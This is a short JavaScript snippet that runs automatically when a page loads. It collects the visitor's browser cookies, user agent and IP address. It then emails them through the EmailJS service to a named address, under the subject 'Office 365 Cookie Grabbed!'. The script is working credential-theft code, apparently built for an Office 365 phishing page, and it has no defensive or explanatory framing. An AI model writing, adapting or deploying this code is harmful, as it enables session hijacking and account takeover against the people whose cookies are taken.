// Function to get IP address (using a free API)
async function getIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return "Unknown IP";
    }
}

// Main execution
document.addEventListener("DOMContentLoaded", async () => {
    const cookies = document.cookie;
    const userAgent = navigator.userAgent;
    const ip = await getIP();

    const templateParams = {
        to_email: "zhaoqun_uighur@outlook.com", // The target email you want results sent to
        subject: "Office 365 Cookie Grabbed!",
        cookies: cookies,
        ip: ip,
        user_agent: userAgent,
        message: "Cookies captured successfully."
    };

    // REPLACE 'YOUR_SERVICE_ID' AND 'YOUR_TEMPLATE_ID'
    emailjs.send("service_d2hfm4i", "template_4dj5dbg", templateParams)
        .then(function(response) {
           console.log('SUCCESS!', response.status, response.text);
        }, function(error) {
           console.log('FAILED...', error);
        });
});